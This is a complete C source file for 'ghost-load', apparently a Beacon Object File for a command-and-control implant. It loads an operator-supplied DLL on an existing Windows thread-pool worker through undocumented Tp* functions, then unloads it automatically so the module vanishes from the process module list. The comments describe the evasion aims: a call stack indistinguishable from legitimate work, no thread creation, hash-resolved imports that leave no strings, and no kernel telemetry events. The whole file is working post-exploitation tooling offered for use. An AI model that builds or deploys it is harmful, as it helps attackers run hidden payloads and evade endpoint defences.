/*
 * ghost-load -- Thread pool deferred DLL execution with automatic
 *               post-callback unload via TpCallbackUnloadDllOnCompletion.
 *
 * Novel primitive chain:
 *
 *   Loads a DLL and executes it on an existing thread pool worker via
 *   the undocumented TpAllocWork / TpPostWork path, then schedules
 *   automatic unload through TpCallbackUnloadDllOnCompletion.  After
 *   the callback returns, the pool infrastructure calls FreeLibrary --
 *   the DLL disappears from the PEB module list and its memory is freed.
 *
 *   Key empirical findings (confirmed on Windows 11 Build 26100):
 *
 *   1. TpCallbackUnloadDllOnCompletion stores the HMODULE in the
 *      TP_CALLBACK_INSTANCE.  FreeLibrary is deferred until the
 *      callback actually returns, regardless of when the function
 *      is called within the callback.
 *
 *   2. The DLL remains loaded while the callback executes, even after
 *      TpCallbackUnloadDllOnCompletion has been called.
 *
 *   3. TpDisassociateCallback + TpCallbackUnloadDllOnCompletion can
 *      be called in either order without crashing (undocumented).
 *
 *   4. Call stack from within the callback is indistinguishable from
 *      any legitimate thread pool work item:
 *        [0] payload.dll
 *        [1] ntdll!TppWorkpExecuteCallback
 *        [2] ntdll!TppWorkerThread
 *        [3] kernel32!BaseThreadInitThunk
 *        [4] ntdll!RtlUserThreadStart
 *
 *   No CreateThread, no NtCreateThreadEx, no APC, no context manipulation.
 *   No privilege requirement: identical under admin and standard user.
 *
 * All exports resolved via PEB walk + DJB2 hash (zero string residue).
 * No Nt* syscalls used -- all operations through user-mode ntdll
 * functions (Tp*, Ldr*), so zero ETW-TI kernel events are generated
 * by the BOF itself.
 *
 * Args (operator):
 *   1. z-string: DLL path (full path on target)
 *   2. z-string: export name (empty = DllMain-only execution)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (avoid winternl.h / ntdef.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} GL_USTR;

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    char  *Buffer;
} GL_ASTR;

/* ======================================================================
 * Infrastructure headers
 *
 * Only resolve.h is needed.  All APIs used are user-mode ntdll
 * functions (Tp*, Ldr*), not Nt* syscall stubs, so indirect syscall
 * and stack spoofing infrastructure (syscall.h / spoof.h) are not
 * included.
 * ====================================================================== */

#include "resolve.h"

/* ======================================================================
 * DJB2 hash constants for ntdll exports
 * ====================================================================== */

#define H_LdrLoadDll                        0x0307db23u
#define H_LdrGetProcedureAddress            0x2e5a99f6u
#define H_LdrUnloadDll                      0x7afa7706u
#define H_TpAllocWork                       0x35829537u
#define H_TpPostWork                        0xc94fc392u
#define H_TpWaitForWork                     0xa99e7428u
#define H_TpReleaseWork                     0xcb60d48du
#define H_TpCallbackUnloadDllOnCompletion   0x676dde0cu

/* ======================================================================
 * Function pointer typedefs
 *
 * Opaque PVOID for TP_CALLBACK_INSTANCE and TP_WORK since these are
 * opaque pointers in the Windows API.
 * ====================================================================== */

typedef NTSTATUS (NTAPI *fn_LdrLoadDll)(PWSTR, PULONG, GL_USTR *, PVOID *);
typedef NTSTATUS (NTAPI *fn_LdrGetProcAddr)(PVOID, GL_ASTR *, ULONG, PVOID *);
typedef NTSTATUS (NTAPI *fn_LdrUnloadDll)(PVOID);

typedef NTSTATUS (NTAPI *fn_TpAllocWork)(PVOID *, PVOID, PVOID, PVOID);
typedef void     (NTAPI *fn_TpPostWork)(PVOID);
typedef void     (NTAPI *fn_TpWaitForWork)(PVOID, BOOL);
typedef void     (NTAPI *fn_TpReleaseWork)(PVOID);
typedef void     (NTAPI *fn_TpUnloadDll)(PVOID, PVOID);

/* Payload export: void fn(void) */
typedef void (*fn_payload)(void);

/* ======================================================================
 * Callback context
 *
 * Lives on go()'s stack frame.  Valid while TpWaitForWork blocks the
 * calling thread -- the pool worker accesses it through the Context
 * pointer.  TpWaitForWork provides the cross-thread memory barrier.
 * ====================================================================== */

typedef struct {
    /* Resolved ntdll function pointers */
    fn_LdrLoadDll       pLdrLoadDll;
    fn_LdrGetProcAddr   pLdrGetProcAddr;
    fn_LdrUnloadDll     pLdrUnloadDll;
    fn_TpUnloadDll      pTpUnloadDll;

    /* DLL path as UNICODE_STRING */
    wchar_t  wpath[260];
    GL_USTR  usDll;

    /* Export name as ANSI_STRING */
    char     ename[128];
    GL_ASTR  asExport;
    int      hasExport;

    /* Result -- written by callback, read by go() after TpWaitForWork */
    NTSTATUS status;
    PVOID    hModule;
} GL_CTX;

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination */
static volatile int g_init = 1;

/* ======================================================================
 * Byte-level helpers (CRT-free)
 * ====================================================================== */

static void gl_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * Thread pool callback
 *
 * Runs on an existing pool worker thread.  The DLL is loaded here so
 * DLL_PROCESS_ATTACH executes on the pool thread with a clean stack.
 * ====================================================================== */

static void CALLBACK tp_callback(PVOID instance, PVOID context, PVOID work)
{
    GL_CTX  *ctx = (GL_CTX *)context;
    NTSTATUS st;
    PVOID    hMod = NULL;

    (void)work;

    /* Load DLL -- DLL_PROCESS_ATTACH runs on this pool worker thread */
    st = ctx->pLdrLoadDll(NULL, NULL, &ctx->usDll, &hMod);
    if (st != 0 || !hMod) {
        ctx->status  = st ? st : (NTSTATUS)0xC0000135L;
        ctx->hModule = NULL;
        return;
    }
    ctx->hModule = hMod;

    /* Call named export if specified */
    if (ctx->hasExport) {
        PVOID pfn = NULL;
        st = ctx->pLdrGetProcAddr(hMod, &ctx->asExport, 0, &pfn);
        if (st == 0 && pfn) {
            ((fn_payload)pfn)();
        } else {
            ctx->status = st ? st : (NTSTATUS)0xC0000139L;
            /* Still unload the DLL before returning */
            ctx->pTpUnloadDll(instance, hMod);
            return;
        }
    }

    /* Schedule auto-unload: pool calls FreeLibrary after we return */
    ctx->pTpUnloadDll(instance, hMod);
    ctx->status = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    datap   parser;
    char   *dllPath    = NULL;
    int     dllPathLen = 0;
    char   *expName    = NULL;
    int     expLen     = 0;

    PVOID   ntdll = NULL;
    GL_CTX  ctx;
    int     i;

    fn_TpAllocWork   pTpAllocWork;
    fn_TpPostWork    pTpPostWork;
    fn_TpWaitForWork pTpWaitForWork;
    fn_TpReleaseWork pTpReleaseWork;
    PVOID            pWork = NULL;
    NTSTATUS         st;

    /* ---- Null-args guard (COFFLoader passes go(NULL,0) with no args) */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    dllPath = BeaconDataExtract(&parser, &dllPathLen);
    expName = BeaconDataExtract(&parser, &expLen);

    if (!dllPath || dllPathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    /* ---- Zero context ---------------------------------------------- */
    gl_zero((volatile BYTE *)&ctx, sizeof(ctx));

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- Resolve all required ntdll exports by hash ---------------- */
    ctx.pLdrLoadDll     = (fn_LdrLoadDll)    resolve_export(ntdll, H_LdrLoadDll);
    ctx.pLdrGetProcAddr = (fn_LdrGetProcAddr) resolve_export(ntdll, H_LdrGetProcedureAddress);
    ctx.pLdrUnloadDll   = (fn_LdrUnloadDll)   resolve_export(ntdll, H_LdrUnloadDll);
    ctx.pTpUnloadDll    = (fn_TpUnloadDll)    resolve_export(ntdll, H_TpCallbackUnloadDllOnCompletion);

    pTpAllocWork   = (fn_TpAllocWork)   resolve_export(ntdll, H_TpAllocWork);
    pTpPostWork    = (fn_TpPostWork)    resolve_export(ntdll, H_TpPostWork);
    pTpWaitForWork = (fn_TpWaitForWork) resolve_export(ntdll, H_TpWaitForWork);
    pTpReleaseWork = (fn_TpReleaseWork) resolve_export(ntdll, H_TpReleaseWork);

    if (!ctx.pLdrLoadDll || !ctx.pLdrGetProcAddr || !ctx.pLdrUnloadDll ||
        !ctx.pTpUnloadDll || !pTpAllocWork || !pTpPostWork ||
        !pTpWaitForWork || !pTpReleaseWork) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Build DLL path as UNICODE_STRING -------------------------- */
    for (i = 0; i < dllPathLen - 1 && i < 259; i++)
        ctx.wpath[i] = (wchar_t)(unsigned char)dllPath[i];
    ctx.wpath[i] = L'\0';
    ctx.usDll.Length        = (USHORT)(i * sizeof(wchar_t));
    ctx.usDll.MaximumLength = ctx.usDll.Length + sizeof(wchar_t);
    ctx.usDll.Buffer        = ctx.wpath;

    /* ---- Build export name as ANSI_STRING (if provided) ------------ */
    if (expName && expLen > 1) {
        int elen = expLen - 1;
        if (elen > 127) elen = 127;
        for (i = 0; i < elen; i++)
            ctx.ename[i] = expName[i];
        ctx.ename[elen] = '\0';
        ctx.asExport.Length        = (USHORT)elen;
        ctx.asExport.MaximumLength = (USHORT)(elen + 1);
        ctx.asExport.Buffer        = ctx.ename;
        ctx.hasExport = 1;
    }

    /* ---- Sentinel result status ------------------------------------ */
    ctx.status  = (NTSTATUS)0xC00000BBL;
    ctx.hModule = NULL;

    /* ---- Create thread pool work item ------------------------------ */
    st = pTpAllocWork(&pWork, (PVOID)tp_callback, &ctx, NULL);
    if (st != 0 || !pWork) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        g_init = 0; return;
    }

    /* ---- Submit to pool and wait for completion -------------------- */
    pTpPostWork(pWork);
    pTpWaitForWork(pWork, FALSE);
    pTpReleaseWork(pWork);

    /* ---- Report result --------------------------------------------- */
    if (ctx.status != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)ctx.status);
        g_init = 0; return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "OK %p", ctx.hModule);
    g_init = 0;

#endif /* _WIN64 */
}
